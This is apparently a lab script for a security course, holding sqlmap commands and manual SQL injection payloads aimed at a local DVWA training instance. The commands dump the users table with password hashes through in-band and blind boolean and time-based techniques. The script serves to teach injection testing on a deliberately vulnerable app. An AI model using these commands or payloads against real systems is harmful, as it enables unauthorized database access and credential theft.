#!/bin/bash
# SPTI Lab 14 — sqlmap reference commands for the SQL Injection exercises.
#
# The cookie value below is a placeholder — copy your real PHPSESSID from the
# browser developer tools (F12 → Application → Cookies) after logging in to
# DVWA at MEDIUM difficulty.
#
# Usage from a Kali shell:
#   bash configs/sqlmap-commands.sh

set -euo pipefail

DVWA_URL="http://127.0.0.1/DVWA"
COOKIE='security=medium; PHPSESSID=REPLACE_ME'

echo
echo "============================================================"
echo "  1. SQL Injection (in-band) — confirm injection + dump users"
echo "============================================================"
# DVWA medium uses POST with a dropdown. We point sqlmap at the form and let
# it POST the id parameter. --batch accepts default sqlmap prompts.
sqlmap \
  -u "$DVWA_URL/vulnerabilities/sqli/" \
  --cookie="$COOKIE" \
  --data="id=1&Submit=Submit" \
  --method=POST \
  --batch \
  -p id \
  --dbs

# Once you know the database is `dvwa`, dump the users table including hashes.
sqlmap \
  -u "$DVWA_URL/vulnerabilities/sqli/" \
  --cookie="$COOKIE" \
  --data="id=1&Submit=Submit" \
  --method=POST \
  --batch \
  -p id \
  -D dvwa -T users --dump

echo
echo "============================================================"
echo "  2. Blind SQL Injection — boolean / time techniques"
echo "============================================================"
# DVWA's blind page only reports "User ID exists" or "...is MISSING". sqlmap
# detects boolean-based and time-based blind without any visible output.
sqlmap \
  -u "$DVWA_URL/vulnerabilities/sqli_blind/" \
  --cookie="$COOKIE" \
  --data="id=1&Submit=Submit" \
  --method=POST \
  --batch \
  -p id \
  --technique=BT \
  --dbs

sqlmap \
  -u "$DVWA_URL/vulnerabilities/sqli_blind/" \
  --cookie="$COOKIE" \
  --data="id=1&Submit=Submit" \
  --method=POST \
  --batch \
  -p id \
  --technique=BT \
  -D dvwa -T users --dump

echo
echo "============================================================"
echo "  Manual payloads (for the report)"
echo "============================================================"
cat <<'PAYLOADS'

In-band (medium — id is numeric and unquoted, escape does nothing):

    id=1 OR 1=1                                          # all rows
    id=0 UNION SELECT user, password FROM users          # extract creds
    id=0 UNION SELECT user, NULL FROM users              # column-count test

Blind boolean (one character at a time):

    id=1 AND SUBSTRING((SELECT user FROM users LIMIT 0,1),1,1)='a'
    id=1 AND SUBSTRING((SELECT user FROM users LIMIT 0,1),1,1)='b'
    ...

Blind time-based (no observable difference in HTML output):

    id=1 AND IF(SUBSTRING((SELECT user FROM users LIMIT 0,1),1,1)='a', SLEEP(5), 0)

PAYLOADS
